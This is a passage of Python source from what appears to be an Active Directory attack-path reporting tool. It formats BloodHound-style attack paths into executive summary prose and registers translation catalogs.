def render_path_summary(path: dict[str, Any], domain: str = "") -> str:
    """Render a 2-3 sentence executive narrative for a full attack path.

    Pulls source / target / steps from the path dict and synthesizes a
    BloodHound-style one-paragraph narrative suitable for report headers or
    web detail views. Works with any step sequence — no hardcoded relations.

    The source / target endpoints are the RAW attack-graph node labels
    (``SVC_TGS@ACTIVE.HTB``, the domain terminal ``ACTIVE.HTB``), stored in the
    BloodHound shouting convention. This is client-facing prose, so both
    endpoints are routed through the shared node-label humanization SSOT
    ``format_graph_node_label`` — the SAME leaf the graph diagram, the path
    title and the web CTEM use — so the narrative reads ``svc_tgs`` /
    ``active.htb`` and never SHOUTS a domain that the rest of the report renders
    lower-case. ``domain`` is the report / path domain; it lets the humanizer
    keep a cross-domain ``@realm`` qualifier (only the casing normalizes) while
    dropping the intra-domain one.

    Args:
        path: The report attack-path record (``source`` / ``target`` / ``steps``).
        domain: The report / path domain, for intra- vs cross-domain compaction.
    """
    if not isinstance(path, dict):
        return ""

    nodes = path.get("nodes") or []
    steps = path.get("steps") or []
    status_raw = str(path.get("status") or "theoretical").strip().lower()
    if status_raw in {"success", "succeeded"}:
        status_raw = "exploited"
    elif status_raw in {"failed", "error"}:
        status_raw = "attempted"

    # Resolve display names for the endpoints
    source = str(path.get("source") or "").strip()
    target = str(path.get("target") or "").strip()
    if not source and steps:
        first = steps[0] if isinstance(steps[0], dict) else {}
        details = first.get("details") if isinstance(first, dict) else {}
        if isinstance(details, dict):
            source = str(details.get("from") or "").strip()
    if not target and steps:
        last = steps[-1] if isinstance(steps[-1], dict) else {}
        details = last.get("details") if isinstance(last, dict) else {}
        if isinstance(details, dict):
            target = str(details.get("display_to") or details.get("to") or "").strip()
    # Humanize the real endpoints at the client boundary through the shared
    # node-label SSOT (a bare-domain terminal -> lower-case, a shouting UPN ->
    # human-cased sAMAccountName, a cross-domain qualifier preserved). Applied
    # only to a non-empty label; a placeholder phrase (e.g. "Unauthenticated
    # (null session)") passes through the SSOT unchanged.
    from adscan_core.reporting.principal_display import format_graph_node_label

    if source:
        source = format_graph_node_label(source, domain)
    if target:
        target = format_graph_node_label(target, domain)
    source_is_placeholder = not source
    target_is_placeholder = not target
    if source_is_placeholder:
        source = _prose.path_source_fallback()
    if target_is_placeholder:
        target = _prose.path_target_fallback()

    # Collect unique technique labels in path order. This is client-facing
    # narrative prose, so it uses the BUSINESS phrase ("Credentials in a
    # Network Share") via the shared label SSOT — never a raw CamelCase edge
    # slug ("PasswordInShare"), which reads as jargon to an executive reader.
    try:
        from adscan_internal.services.attack_relation_labels import (
            business_relation_phrase,
        )

        label_fn = business_relation_phrase
    except Exception:

        def label_fn(s: str) -> str:  # type: ignore[misc]
            return str(s)

    from adscan_core.reporting.kit_facts import count_chain_reconciliation  # noqa: PLC0415

    seen: set[str] = set()
    techniques: list[str] = []
    for step in steps:
        if not isinstance(step, dict):
            continue
        rel = step.get("action") or step.get("relation") or step.get("type")
        if not rel:
            continue
        if count_chain_reconciliation([step])[2]:
            # A structural group-membership hop is not a technique: the sentence
            # beside it counts technique steps, so it names technique steps only.
            continue
        lbl = label_fn(str(rel))
        if lbl.lower() in seen:
            continue
        seen.add(lbl.lower())
        techniques.append(lbl)

    # Technique steps, the one step count every client surface states: a
    # structural group-membership hop is a directory fact, not a step (the
    # card's reconciling footnote says how many hops were structural). SSOT:
    # ``kit_facts.count_chain_reconciliation``.
    step_count, _hops, _structural = count_chain_reconciliation(
        [s if isinstance(s, dict) else {"relation": s} for s in steps if isinstance(s, (dict, str))]
    )
    if step_count <= 0:
        # A route made only of membership hops still names how long it is.
        step_count = _hops
    status_sentence = _STATUS_SENTENCE.get(status_raw, _STATUS_SENTENCE["theoretical"])
    if status_raw == "blocked":
        # Reconcile the sentence with the badge. A ``blocked`` path carrying the
        # safety marker is restraint, and the sentence states WHERE the withheld
        # step sits. A ``blocked`` path with NO marker is not restraint at all:
        # ADscan never attributes a non-execution to a control in the client's
        # environment, so it reads as an execution that did not complete, the
        # same answer the display bucket and the chip give it.
        from adscan_internal.services.destructive_action_policy import (  # noqa: PLC0415
            safety_abstention_position,
        )

        position = safety_abstention_position(path)
        if position:
            status_sentence = _SAFETY_ABSTENTION_POSITION_SENTENCE.get(
                position, _STATUS_SENTENCE["blocked"]
            )
        else:
            status_sentence = _STATUS_SENTENCE["attempted"]

    parts: list[str] = []
    if len(nodes) >= 2:
        parts.append(
            _prose.path_reach_sentence(source=source, target=target, step_count=step_count)
        )
    else:
        parts.append(_prose.path_target_sentence(target))

    techniques_sentence = _prose.path_techniques_sentence(techniques)
    if techniques_sentence:
        parts.append(techniques_sentence)

    parts.append(_prose.path_status_sentence(status_sentence))
    return join_sentences(parts)


def _install_step_state_provider() -> None:
    """Make this catalog the object-state provider for every diagram and graph."""
    from adscan_core.reporting.object_state_track import (  # noqa: PLC0415
        set_step_state_provider,
    )

    set_step_state_provider(step_state_semantics)


_install_step_state_provider()


def _register_step_overlay_catalog() -> None:
    """Make the step catalog's translations visible to guard 4 and ``scripts/i18n_stale.py``."""
    from adscan_core.reporting.i18n.catalog_overlay import (  # noqa: PLC0415
        TRANSLATABLE_STEP_FIELDS,
        OverlayCatalog,
        register_overlay_catalog,
    )

    register_overlay_catalog(
        OverlayCatalog(
            name=_STEP_OVERLAY_CATALOG,
            id_prefix="step:",
            schema=TRANSLATABLE_STEP_FIELDS,
            english=lambda: {
                relation: step_translatable_source(entry)
                for relation, entry in ATTACK_STEP_CATALOG.items()
            },
            packages=lambda: _step_overlay_packages(),  # late-bound, so a test can swap the index
        )
    )


_register_step_overlay_catalog()
